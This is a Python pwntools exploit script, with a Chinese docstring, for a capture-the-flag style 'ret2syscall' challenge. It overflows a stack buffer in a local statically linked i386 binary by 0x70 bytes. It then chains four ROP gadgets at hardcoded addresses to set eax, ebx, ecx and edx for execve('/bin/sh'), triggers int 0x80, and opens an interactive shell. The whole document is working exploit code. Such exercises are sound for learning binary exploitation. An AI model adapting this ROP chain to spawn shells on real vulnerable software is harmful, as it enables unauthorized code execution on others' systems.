#!/usr/bin/env python3
"""ret2syscall：没有 system()，用 ROP 拼出 execve 系统调用。

目标
    ret/rop（静态链接的 i386 程序，题目中的 ret2syscall）

要素
    NX on / no canary / no PIE；.rodata 中有 "/bin/sh" @ 0x080be408，但没有 system()。

利用思路
    execve 的系统调用约定：eax = 11、ebx = addr("/bin/sh")、ecx = 0、edx = 0，
    随后 int 0x80。用 ROPgadget 找出四个 gadget，按顺序铺在栈上。
    gadget 已用 objdump 逐条确认：
        0x080bb196  pop eax ; ret
        0x0806eb91  pop ecx ; pop ebx ; ret
        0x0806eb6a  pop edx ; ret
        0x08049421  int 0x80
    栈偏移同其他题：0x6c + 4 = 0x70。

运行：python src/exp_rop/ret2syscall.py
"""

from pathlib import Path

from pwn import context, flat, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "rop"

OFFSET = 0x70

POP_EAX = 0x080BB196
POP_ECX_POP_EBX = 0x0806EB91
POP_EDX = 0x0806EB6A
INT_0X80 = 0x08049421
BINSH = 0x080BE408

SYS_EXECVE = 11

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        POP_EAX, SYS_EXECVE,          # eax = 11
        POP_ECX_POP_EBX, 0, BINSH,    # ecx = 0, ebx = "/bin/sh"
        POP_EDX, 0,                   # edx = 0
        INT_0X80,                     # 触发系统调用
    )


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(b"What do you plan to do?\n")
    p.sendline(payload())
    p.interactive()


if __name__ == "__main__":
    main()
